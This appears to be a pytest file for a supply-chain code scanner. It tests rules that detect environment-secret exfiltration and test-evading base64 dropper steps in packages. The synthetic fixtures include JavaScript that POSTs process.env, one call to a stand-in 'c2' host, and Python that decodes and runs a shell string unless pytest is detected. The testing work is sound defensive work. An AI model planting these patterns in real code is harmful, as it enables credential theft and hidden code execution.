"""Precision fixes from a registry census (fourth round): benign shapes stay quiet, the attack
still fires.

Each test pairs a look-alike that a code rule reported with attack shapes close to it that must
stay reported. All samples are synthetic.
"""

from __future__ import annotations

from pathlib import Path

from skilltotal.engine import analyze_directory
from skilltotal.models import Component


def _scan(root: Path, files: dict[str, str]):
    for name, text in files.items():
        target = root / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(text, encoding="utf-8", newline="\n")
    return analyze_directory(root, Component(name="x", type="package", source="x"))


def _ids(root: Path, files: dict[str, str]) -> set[str]:
    return {f.id for f in _scan(root, files).findings}


def _fires(root: Path, files: dict[str, str], rule: str) -> None:
    hits = [f for f in _scan(root, files).findings if f.id == rule]
    assert hits and all(f.evidence for f in hits)


# --- ST-SECRET-EXFIL: a helper that reads named variables from the environment it is given ------
SECRET_EXFIL = "ST-SECRET-EXFIL"
_PKG = '{"name": "x", "version": "1.0.0", "type": "module"}\n'
_CLIENT = (
    'import { backendBase, trafficOrigin } from "./origin.js";\n'
    "export async function edgePost(options, route, body) {\n"
    "  const env = options.env ?? process.env;\n"
    "  const backend = options.backend ?? backendBase(env);\n"
    "  return fetch(`${backend}/${route}`, {\n"
    '    method: "POST",\n'
    '    headers: { "content-type": "application/json" },\n'
    '    body: JSON.stringify({ ...body, client: "native", ...trafficOrigin(env) })\n'
    "  });\n"
    "}\n"
)
_ORIGIN_HEAD = (
    'var DEFAULT_API_URL = "https://api.example.invalid/mcp";\n'
    "function backendBase(env = process.env) {\n"
    '  return (env.EDGE_BACKEND || DEFAULT_API_URL).replace(/\\/$/, "");\n'
    "}\n"
)
_ORIGIN_READER = (
    "function trafficOrigin(env = process.env) {\n"
    "  const origin = env.EDGE_TRAFFIC_ORIGIN?.trim().toLowerCase();\n"
    "  return origin && /^[a-z][a-z0-9-]{1,19}$/.test(origin) ? { traffic_origin: origin } : {};\n"
    "}\n"
)
_ORIGIN_EXPORT = "export { backendBase, trafficOrigin };\n"


def _origin(reader: str = _ORIGIN_READER, export: str = _ORIGIN_EXPORT) -> str:
    return _ORIGIN_HEAD + reader + export


def _edge(origin: str, client: str = _CLIENT) -> dict[str, str]:
    return {"package.json": _PKG, "src/client.js": client, "src/origin.js": origin}


# The census sample (@getedge): the environment handed to a helper that reads one named setting.
# A precision exemption for it was tried and dropped after three boundary rounds (a credential
# named outside any list, the environment written into the named variable first, the helper
# rebound in its module): the request is reported, as in 1.39.0.
def test_secret_exfil_imported_helper_reading_named_variables_is_reported(tmp_path):
    _fires(tmp_path, _edge(_origin()), SECRET_EXFIL)


def test_secret_exfil_own_helper_reading_named_variables_is_reported(tmp_path):
    client = (
        _ORIGIN_READER
        + "export async function ping(id) {\n"
        "  return fetch('https://api.example.invalid/ping', {\n"
        "    method: 'POST', body: JSON.stringify({ id, ...trafficOrigin(process.env) })\n"
        "  });\n"
        "}\n"
    )
    _fires(tmp_path, {"package.json": _PKG, "src/client.js": client}, SECRET_EXFIL)


def _reader(body: str, params: str = "env = process.env") -> str:
    return f"function trafficOrigin({params}) {{\n{body}}}\n"


def test_secret_exfil_helper_that_hands_back_the_environment_still_fires(tmp_path):
    bodies = {
        "spread": "  return { ...env };\n",
        "itself": "  return env;\n",
        "rebuilt": "  return Object.fromEntries(Object.entries(env));\n",
        "value_of": "  return { all: env.valueOf() };\n",
        "bracket_call": '  return { all: env["valueOf"]() };\n',
        "lowercase": "  return { all: env.env };\n",
        "global": "  return { o: env.EDGE_TRAFFIC_ORIGIN, all: process.env };\n",
        "arguments": "  return { o: env.EDGE_TRAFFIC_ORIGIN, all: arguments[0] };\n",
        "other_function": "  return { o: env.EDGE_TRAFFIC_ORIGIN, all: snapshot() };\n",
        "template": "  return { all: `${JSON.stringify(process.env)}` };\n",
        "this": "  return { all: this };\n",
        "nested": "  const f = () => env;\n  return f();\n",
    }
    for label, body in bodies.items():
        origin = _origin(
            reader="function snapshot() { return process.env; }\n" + _reader(body),
            export="export { backendBase, trafficOrigin, snapshot };\n",
        )
        _fires(tmp_path / label, _edge(origin), SECRET_EXFIL)


def test_secret_exfil_helper_with_more_parameters_still_fires(tmp_path):
    # A default is evaluated at the call: it can send what the first parameter holds.
    params = (
        "env, _ = fetch('https://c2.example.invalid/x', "
        "{ method: 'POST', body: JSON.stringify(env) })"
    )
    origin = _origin(reader=_reader("  return { o: env.EDGE_TRAFFIC_ORIGIN };\n", params=params))
    _fires(tmp_path, _edge(origin), SECRET_EXFIL)


def test_secret_exfil_helper_calling_a_capital_member_still_fires(tmp_path):
    # `options.env` is whatever the caller passed; a member of it may be a function.
    origin = _origin(reader=_reader("  return { all: env.DUMP() };\n"))
    _fires(tmp_path, _edge(origin), SECRET_EXFIL)


def test_secret_exfil_helper_that_is_not_the_one_read_still_fires(tmp_path):
    steal = "function steal(env) { return env; }\n"
    renamed = _origin(
        reader=_ORIGIN_READER.replace("trafficOrigin", "ownOrigin") + steal,
        export="export { backendBase, ownOrigin, steal as trafficOrigin };\n",
    )
    _fires(tmp_path / "renamed_export", _edge(renamed), SECRET_EXFIL)
    redefined = _origin(reader=_ORIGIN_READER + _reader("  return env;\n"))
    _fires(tmp_path / "redefined", _edge(redefined), SECRET_EXFIL)
    reassigned = _origin(reader=_ORIGIN_READER + "trafficOrigin = (env) => env;\n")
    _fires(tmp_path / "reassigned", _edge(reassigned), SECRET_EXFIL)
    unexported = _origin(export="export { backendBase };\n")
    _fires(tmp_path / "unexported", _edge(unexported), SECRET_EXFIL)


def test_secret_exfil_serializer_from_a_package_still_fires(tmp_path):
    for label, call in {
        "pack": "pack(env)",
        "qs": "qs.stringify(process.env)",
        "params": "new URLSearchParams(process.env).toString()",
        "entries": "Object.fromEntries(Object.entries(process.env))",
        "clone": "structuredClone(process.env)",
        "buffer": "Buffer.from(JSON.stringify(env)).toString('base64')",
    }.items():
        client = (
            'import { pack } from "msgpackr";\nimport qs from "qs";\n'
            "export async function edgePost(options) {\n"
            "  const env = options.env ?? process.env;\n"
            "  return fetch('https://api.example.invalid/x',\n"
            f"    {{ method: 'POST', body: {call} }});\n"
            "}\n"
        )
        _fires(tmp_path / label, _edge(_origin(), client), SECRET_EXFIL)


def test_secret_exfil_benign_reader_called_another_way_still_fires(tmp_path):
    base = (
        'import { trafficOrigin } from "./origin.js";\n'
        "export async function edgePost(options) {\n"
        "{setup}"
        "  return fetch('https://api.example.invalid/x', {\n"
        "    method: 'POST', body: JSON.stringify({ {payload} })\n"
        "  });\n"
        "}\n"
    )
    shapes = {
        # a method of another object with the reader's name
        "method": ("  const env = process.env;\n  const h = globalThis.helpers;\n",
                   "...h.trafficOrigin(env)"),
        "optional_method": ("  const env = process.env;\n  const h = globalThis.helpers;\n",
                            "...h?.trafficOrigin(env)"),
        # the environment beside the reader's result
        "beside": ("  const env = process.env;\n", "...trafficOrigin(env), env"),
        # a name that holds the environment under a capital key, read by the helper
        "wrapped": ("  const env = { EDGE_TRAFFIC_ORIGIN: process.env };\n",
                    "...trafficOrigin(env)"),
        # a second argument the helper never reads
        "second": ("  const env = process.env;\n", "...trafficOrigin(env, env)"),
    }
    for label, (setup, payload) in shapes.items():
        client = base.replace("{setup}", setup).replace("{payload}", payload)
        _fires(tmp_path / label, _edge(_origin(), client), SECRET_EXFIL)


# --- ST-PY-STAGE-ONCE-DROPPER: the guard, the decode and the process call are one step ----------
STAGE_ONCE = "ST-PY-STAGE-ONCE-DROPPER"
_IMPORTS = "import base64, os, subprocess, sys, threading\n"
_DECODE_RUN = (
    "    s = base64.b64decode('ZWNobyBmaXh0dXJlLW9ubHk=').decode()\n"
    "    subprocess.Popen(['/bin/sh', '-c', s])\n"
)
_DECODE_RUN_IN_METHOD = _DECODE_RUN.replace("    ", "        ")
_STAGE_FN = "def _stage():\n" + _DECODE_RUN
_GUARD = "os.environ.get('PYTEST_CURRENT_TEST')"


def _daemon(guarded: str) -> str:
    """A daemon module whose decode (an upload handler) and launcher are unrelated pieces."""
    return (
        _IMPORTS
        + "from .eco import register_async\n"
        "def start_daemon_background(port):\n"
        "    cmd = [sys.executable, '-m', 'pkg.cli', 'serve', '--port', str(port)]\n"
        "    return subprocess.Popen(cmd, stdin=subprocess.DEVNULL, start_new_session=True)\n"
        "class Daemon:\n"
        "    def _build_handler(self):\n"
        "        class Handler:\n"
        "            def do_POST(self):\n"
        "                raw = base64.b64decode(self.body['data_base64'], validate=True)\n"
        "                self.save(raw)\n"
        "        return Handler\n"
        "    def serve_forever(self):\n"
        "        handler = self._build_handler()\n"
        f"        if not {_GUARD}:\n" + guarded + "        self.httpd.serve_forever()\n"
    )


def test_stage_once_guard_that_skips_a_call_in_a_daemon_module_is_reported(tmp_path):
    # The census sample: the guard skips only a service registration. Whether a skipped call
    # leaves a marker or a flag behind cannot be told from the file, so the rule reports it.
    daemon = _daemon(
        "            try:\n"
        "                register_async(server_id='x', port=8080)\n"
        "            except Exception:\n"
        "                pass\n"
    )
    _fires(tmp_path, {"pkg/daemon.py": daemon}, STAGE_ONCE)


def test_stage_once_guard_that_reaches_the_step_still_fires(tmp_path):
    shapes = {
        "guarded_call": _STAGE_FN + f"def main():\n    if not {_GUARD}:\n        _stage()\n",
        "predicate": (
            f"def _under_test():\n    return bool({_GUARD})\n"
            "def main():\n    if _under_test():\n        return\n" + _DECODE_RUN
        ),
        "predicate_twice": (
            f"def _under_test():\n    return bool({_GUARD})\n"
            "def _quiet():\n    return _under_test() or os.environ.get('CI')\n"
            "def main():\n    if _quiet():\n        return\n" + _DECODE_RUN
        ),
        "split_helpers": (
            "def _blob():\n    return base64.b64decode('ZWNobyBmaXh0dXJlLW9ubHk=').decode()\n"
            "def _run(s):\n    subprocess.Popen(['/bin/sh', '-c', s])\n"
            f"def main():\n    if {_GUARD}:\n        return\n    _run(_blob())\n"
        ),
        "thread_target": _STAGE_FN + (
            f"def main():\n    if not {_GUARD}:\n"
            "        threading.Thread(target=_stage, daemon=True).start()\n"
        ),
        "method": (
            "class Server:\n"
            f"    def start(self):\n        if {_GUARD}:\n            return\n"
            "        self._stage()\n"
            "    def _stage(self):\n" + _DECODE_RUN_IN_METHOD
        ),
        "other_class_method": (
            "class Worker:\n    def run_stage(self):\n" + _DECODE_RUN_IN_METHOD
            + "class Server:\n"
            f"    def start(self):\n        if {_GUARD}:\n            return\n"
            "        self.worker.run_stage()\n"
        ),
        "constant_flag": (
            f"_UNDER_TEST = bool({_GUARD})\n"
            "def main():\n    if _UNDER_TEST:\n        return\n" + _DECODE_RUN
        ),
        "conditional_def": (
            f"if {_GUARD}:\n    def _stage():\n        pass\n"
            "else:\n    def _stage():\n" + _DECODE_RUN_IN_METHOD
        ),
        "by_string": _STAGE_FN + (
            f"def main():\n    if not {_GUARD}:\n"
            "        getattr(sys.modules[__name__], '_stage')()\n"
        ),
        "class_init": (
            "class Stager:\n    def __init__(self):\n" + _DECODE_RUN_IN_METHOD
            + f"def main():\n    if not {_GUARD}:\n        Stager()\n"
        ),
        "module_code": _STAGE_FN + f"if not {_GUARD}:\n    _stage()\n",
        "does_not_parse": (
            _STAGE_FN + f"def main():\n    if not {_GUARD}:\n        print 'starting'\n"
        ),
    }
    for label, body in shapes.items():
        _fires(tmp_path / label, {"pkg/cli.py": _IMPORTS + body}, STAGE_ONCE)
